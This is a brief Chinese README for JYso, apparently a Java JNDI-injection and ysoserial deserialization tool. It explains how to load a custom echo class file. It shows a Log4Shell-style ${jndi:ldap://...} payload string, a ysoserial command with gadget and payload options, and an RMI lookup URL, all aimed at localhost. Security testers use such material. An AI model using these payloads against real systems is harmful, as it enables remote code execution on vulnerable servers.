# 注意

原回显类模块已被删除，可通过别的工具生成class文件，或者自定义自己的回显类来调用

# 使用说明

```
${jndi:ldap://127.0.0.1:1389/ELProcessor/M-LF-~/.JYso/Echo.class}
```

+ ysoserial
LF- 后面指定class的绝对路径或相对路径即可
```
java -jar JYso-[version].jar -y -g [Gadget] -p "LF-Echo.class"
```

```
rmi://127.0.0.1:1099/basic/M-LF-Echo.class
```